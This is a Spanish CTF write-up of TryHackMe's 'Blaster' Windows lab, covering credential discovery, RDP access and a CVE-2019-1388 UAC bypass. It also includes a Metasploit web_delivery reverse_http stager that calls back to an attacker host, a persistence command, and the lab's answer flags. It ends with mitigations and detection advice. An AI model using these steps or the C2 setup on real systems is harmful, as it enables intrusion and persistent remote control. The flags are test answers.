- **Plataforma:** TryHackMe
- **Dificultad:** Fácil
- **SO / Categoría:** Windows Server 2016 / IIS + RDP / Reutilización de Credenciales / UAC Bypass (CVE-2019-1388) / Post-Explotación (C2 + Persistencia)
- **Fecha:** 2026-12-30

---

## 1. Resumen Ejecutivo

**Blaster** es una máquina Windows de dificultad fácil en TryHackMe, tercera de la serie tras Blue e Ice. A diferencia de sus predecesoras, el acceso inicial **no depende de un exploit de servicio de red**, sino de una cadena de descubrimiento web y reutilización de credenciales: un **IIS 10.0** (`80/tcp`) aloja un blog oculto en `/retro` donde el usuario `Wade` dejó su contraseña en texto plano en un comentario. Esa credencial permite autenticarse por **RDP** (`3389/tcp`) y capturar `user.txt`.

La escalada a `NT AUTHORITY\SYSTEM` se realiza por **CVE-2019-1388**, un fallo de elevación de privilegios en el diálogo de UAC de Windows: el binario firmado `hhupd.exe`, abandonado por el usuario en el escritorio, abre una cadena de ventanas (certificado → navegador → diálogo de archivos) que hereda privilegios de SYSTEM, permitiendo lanzar una consola elevada **sin credenciales de administrador**. Finalmente se documenta una fase de **post-explotación (C2 y persistencia)** con Metasploit (`web_delivery` + `reverse_http`), incluida su lectura desde el punto de vista defensivo.

---

## 2. Reconocimiento

### Escaneo de Puertos

Barrido inicial en dos fases (los comandos de Nmap para THM facilitados en clase): descubrimiento de todos los puertos TCP abiertos y posterior enumeración de versiones y scripts por defecto sobre los detectados.

```bash
sudo nmap -p- --open -sS --max-retries 2 --min-rate 2000 -n -Pn 10.129.169.229 -oA nmap/nmap_ports

ports=$(grep -oP '\d+(?=/open)' nmap/nmap_ports.gnmap | paste -sd,)
echo "Puertos detectados: $ports"
[ -n "$ports" ] && sudo nmap -p "$ports" -sCV -n -Pn 10.129.169.229 -oN nmap/nmap_services
```

> **Nota operativa:** las instancias de THM cambian de IP cada vez que se reinician. Durante la resolución la IP varió varias veces; en este writeup se fija `10.129.169.229` por coherencia. El uso de `-Pn` es obligatorio: Windows no responde a ICMP echo por defecto, así que sin esa opción Nmap descartaría el host como caído y no escanearía ningún puerto.

**Puertos abiertos detectados:**

- `80/tcp` — `http` (**Microsoft IIS httpd 10.0**), título `IIS Windows Server`, método `TRACE` habilitado.
- `3389/tcp` — `ms-wbt-server` (**Microsoft Terminal Services**, RDP).

**Información adicional destacada (`rdp-ntlm-info` + `ssl-cert`):**

- **Nombre de equipo:** `RETROWEB` / `RetroWeb` (máquina *standalone*, `WORKGROUP`).
- **Versión de producto:** `10.0.14393` → **Windows Server 2016** (*conocimiento técnico externo*: el build `14393` corresponde a Server 2016 RTM / 1607).
- **Certificado RDP:** autofirmado (`commonName=RetroWeb`).

![Escaneo completo de puertos TCP abiertos con Nmap](_adjuntos/MaquinaBlaster-NmapPuertos.png)

![Enumeración de servicios y versiones con Nmap](_adjuntos/MaquinaBlaster-NmapServicios.png)

> **Lectura clave:** solo dos puertos y ningún servicio exótico. El `80/tcp` muestra la **página por defecto** de IIS (no hay aplicación en la raíz → contenido oculto), y el `3389/tcp` no es un vector de exploit sino un **método de acceso legítimo** si se obtienen credenciales. El nombre del equipo (`RetroWeb`) es una pista temática del contenido a enumerar.

### Enumeración Web

La raíz del `80/tcp` es la página por defecto de IIS, por lo que se busca contenido oculto con `gobuster`. Al tratarse de **IIS (ASP.NET)**, las extensiones candidatas son `.aspx`/`.asp`, no `.php`.

```bash
gobuster dir -u http://10.129.169.229/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x aspx,asp,txt -t 40
```

- Se descubre el directorio **`/retro`** (coherente con el nombre del equipo `RetroWeb`).
- `/retro` aloja un **blog personal** (temática Ready Player One) cuyo autor es el usuario **`Wade`**.

![Descubrimiento del directorio /retro con gobuster](_adjuntos/MaquinaBlaster-Gobuster.png)


![Blog personal en /retro con el usuario Wade](_adjuntos/MaquinaBlaster-RetroBlog.png)

> **Falso positivo descartado:** en los comentarios aparece una referencia a `Chris_Houlihan` que enlaza a una wiki de Zelda. Es relleno temático (*rabbit hole*), no un vector.

Recorriendo los comentarios de cada entrada individual (no la portada), en el post sobre Ready Player One el propio `Wade` deja su contraseña en texto plano, quejándose de problemas para iniciar sesión.

<details markdown="1">
<summary>Ver credencial recuperada (spoiler)</summary>

Comentario de `Wade`: *"Leaving myself a note here just in case I forget how to spell it: `parzival`"* (alias del avatar de Wade Watts en Ready Player One).

![Comentario del blog /retro donde Wade deja su contraseña en texto plano](_adjuntos/MaquinaBlaster-Password.png)

</details>

---

## 3. Explotación

### Vulnerabilidad Identificada

**Reutilización de credenciales expuestas + RDP accesible.** No hay fallo de software en el acceso inicial: la contraseña del usuario `Wade`, filtrada en un comentario público del blog, es válida para el servicio RDP expuesto en `3389/tcp`. La causa raíz es de configuración y de higiene de credenciales, no de código.

### Ejecución del Exploit (Acceso Inicial)

Se usa `xfreerdp` como cliente RDP. El flag `/cert:ignore` es necesario porque el certificado del servidor es **autofirmado** (visto en el `ssl-cert` del reconocimiento); en un entorno real ese aviso no debería ignorarse a ciegas.

```bash
xfreerdp /v:10.129.169.229 /u:Wade /p:'parzival' /cert:ignore +clipboard /dynamic-resolution
```

- `/u:Wade` — Windows no distingue mayúsculas en nombres de usuario.
- `/p:'parzival'` — comillas simples por higiene ante caracteres especiales.

Se obtiene una sesión gráfica como `RetroWeb\Wade`. La flag de usuario se lee desde consola para dejar evidencia:

```cmd
type C:\Users\Wade\Desktop\user.txt
```

<details markdown="1">
<summary>Ver flag de usuario (spoiler)</summary>

`user.txt` → `THM{HACK_PLAYER_ONE}`

</details>

---

## 4. Escalada de Privilegios

### Enumeración Interna

El enunciado orienta la enumeración a *"qué estaba haciendo el usuario"*. Dos fuentes dejan el rastro:

1. **El escritorio de `Wade`:** contiene un ejecutable fuera de lugar, `hhupd.exe` (utilidad de actualización de HP), que el usuario no limpió tras probarlo.
2. **El historial del navegador:** registra la consulta del **CVE-2019-1388**, la vulnerabilidad que `Wade` estaba investigando.

Metodología reproducible (más allá del historial): un binario sospechoso en el escritorio se identifica con `searchsploit hhupd` o una búsqueda web, que asocia `hhupd.exe` directamente a CVE-2019-1388.

### Obtención de SYSTEM (CVE-2019-1388)

**CVE-2019-1388** es un fallo de elevación de privilegios en el **diálogo de UAC de Windows** (*conocimiento técnico externo*; parcheado por Microsoft en noviembre de 2019). `hhupd.exe` es un binario **legítimo y firmado**; al solicitar elevación, su diálogo de consentimiento corre ya con privilegios de SYSTEM y permite abrir ventanas auxiliares que **heredan** ese nivel. La explotación no requiere credenciales de administrador y es una **cadena de interfaz gráfica**, no un fallo de memoria (por eso no hay módulo de Metasploit que valga: es manual).

Pasos de la cadena, sin introducir ninguna contraseña:

1. Ejecutar `hhupd.exe` → aparece el diálogo de UAC.
2. **Show more details** → **Show information about the publisher's certificate**.
3. En la ventana del certificado, pulsar el hipervínculo del emisor (**Issued by**) → se abre **Internet Explorer como SYSTEM**.
4. En IE: **Archivo → Guardar como**. El diálogo "Guardar como" es un explorador de ficheros que hereda el token de SYSTEM.
5. En el campo de nombre, forzar la vista de ejecutables escribiendo `*.exe` y Enter; navegar a `C:\Windows\System32`.
6. Clic derecho sobre `cmd.exe` → **Abrir**. Se lanza una consola como `NT AUTHORITY\SYSTEM`.

```cmd
whoami
```

![Diálogo del certificado de hhupd.exe con el enlace al emisor](_adjuntos/MaquinaBlaster-CertLink.png)


> **Confirmación útil:** al abrir el diálogo "Guardar como" aparece el error *"C:\Windows\system32\config\systemprofile\Desktop is unavailable"*. Lejos de ser un fallo, **confirma** que el proceso corre bajo el perfil de la cuenta SYSTEM.

Con la consola elevada se lee la flag final desde el escritorio del Administrador:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

<details markdown="1">
<summary>Ver flag de root (spoiler)</summary>

`root.txt` → `THM{COIN_OPERATED_EXPLOITATION}`

</details>

### Post-Explotación: C2 y Persistencia (Metasploit)

Fase final de la sala: convertir el acceso puntual por RDP en un **canal de control remoto (C2)** con persistencia. Se emplea entrega de payload **sin fichero (fileless)** mediante `web_delivery`, que aloja el payload en un servidor web y lo hace ejecutar en memoria vía PowerShell.

```bash
msfconsole
use exploit/multi/script/web_delivery
set TARGET 2
set PAYLOAD windows/meterpreter/reverse_http
set LHOST 192.168.171.107
set SRVPORT 8080
set LPORT 4444
run -j
```

- `TARGET 2` → PSH (PowerShell), verificado con `show targets`.
- `LHOST` → IP de `tun0` (la de la VPN), **nunca** `eth0`.
- `SRVPORT` (servidor web, 8080) y `LPORT` (handler de reconexión, 4444) **deben diferir**; `reverse_http` usa 8080 por defecto y colisiona con `SRVPORT` si no se cambia.

`run -j` genera un comando PowerShell codificado (`powershell.exe -nop -w hidden -e <Base64>`) que se ejecuta en la consola de SYSTEM de la víctima. El stager descarga el payload desde el servidor web y abre la sesión Meterpreter.

![Configuración de web_delivery y comando de entrega generado](_adjuntos/MaquinaBlaster-WebDelivery.png)

Para la persistencia, la sala (antigua) usa el script clásico de Meterpreter con arranque en boot:

```
run persistence -X
```

- `-X` → el agente arranca al **iniciar el sistema** (`-U` sería al login de usuario).
- En Metasploit moderno este script está **deprecado**; el equivalente actual es el módulo `exploit/windows/local/persistence`. La reconexión requiere además un listener permanente (`exploit/multi/handler` con el mismo payload, LHOST y LPORT).

![Configuración de la persistencia en Meterpreter](_adjuntos/MaquinaBlaster-Persistencia.png)

### Síntesis del Vector de Ataque

| # | Fase | Técnica / Hallazgo | Resultado |
| :--- | :--- | :--- | :--- |
| 1 | Reconocimiento | Nmap en dos fases | `80/tcp` IIS 10.0 + `3389/tcp` RDP sobre Windows Server 2016 |
| 2 | Enumeración web | `gobuster -x aspx` | Directorio oculto `/retro` (blog de `Wade`) |
| 3 | Fuga de credencial | Comentario del blog en texto plano | Contraseña de `Wade` (`parzival`) |
| 4 | Acceso inicial | `xfreerdp` con credenciales reutilizadas | Sesión RDP como `RetroWeb\Wade` + `user.txt` |
| 5 | Escalada | CVE-2019-1388 (UAC bypass vía `hhupd.exe`) | Consola como `NT AUTHORITY\SYSTEM` + `root.txt` |
| 6 | Post-explotación | `web_delivery` + `reverse_http` + `persistence -X` | C2 Meterpreter con persistencia en boot |

---

## 5. Conclusión y Mitigación

- **Fallo principal:** combinación de una **fuga de credenciales** (contraseña de `Wade` publicada en texto plano en un comentario del blog), **RDP expuesto** a la red, un usuario con un **binario firmado vulnerable** (`hhupd.exe`) y un **Windows Server 2016 sin el parche de CVE-2019-1388**.

- **Medidas correctivas (por orden de impacto):**
  1. **Eliminar credenciales de contenido público:** ninguna contraseña debe aparecer en posts, comentarios ni ficheros servidos por el web. Auditar el contenido del blog y forzar el cambio de la credencial expuesta.
  2. **Aplicar el parche de CVE-2019-1388:** instalar las actualizaciones de Windows de noviembre de 2019 o posteriores, que corrigen el diálogo de elevación. Como refuerzo, retirar binarios innecesarios (`hhupd.exe`) del sistema.
  3. **Principio de menor privilegio y UAC estricto:** revisar los permisos de los usuarios locales y elevar UAC al nivel máximo para dificultar los bypass basados en herencia de token.
  4. **Restringir y endurecer RDP:** limitar `3389/tcp` por cortafuegos a redes de confianza, exigir NLA y certificados válidos (no autofirmados), y aplicar políticas de contraseñas robustas.
  5. **Reducir superficie HTTP:** deshabilitar el método `TRACE` en IIS (mitiga XST) y no exponer directorios de aplicación sin control de acceso.

- **Detección (*Blue Team*) de la fase C2:** el payload de Meterpreter de serie y la entrega con PowerShell son **ruidosos** y detectables. Un defensor con AV/EDR actualizado debería alertar sobre: ejecución de `powershell.exe` con `-enc`/`-w hidden` (inspeccionable por AMSI, dado que Base64 no es cifrado), **conexiones HTTP salientes anómalas** a una IP externa en puertos `8080`/`4444`, la creación de una **clave de registro `Run`** nueva (persistencia) y procesos lanzados desde `%TEMP%`. Que el ataque funcione aquí se debe a que el laboratorio tiene las defensas rebajadas.

---

## Anexo: Nota sobre la madurez del C2

La técnica de post-explotación de esta sala es didáctica pero **básica**: sirve para entender el flujo C2 (entrega fileless, beacon reverso, persistencia en boot), no como operación sigilosa. En un entorno real con EDR, tanto la firma del payload como los artefactos de persistencia se detectan de inmediato, motivo por el que se desaconseja Metasploit "a pelo" fuera de laboratorio. Los frameworks de C2 maduros reducen esa huella en tres planos —estático (payloads compilados únicos), en memoria (ejecución fileless, *sleep masking*) y de comportamiento/red (tráfico cifrado que imita HTTPS legítimo)—, pero la evasión nunca es invisibilidad: todo implante deja telemetría que el análisis defensivo puede correlacionar.
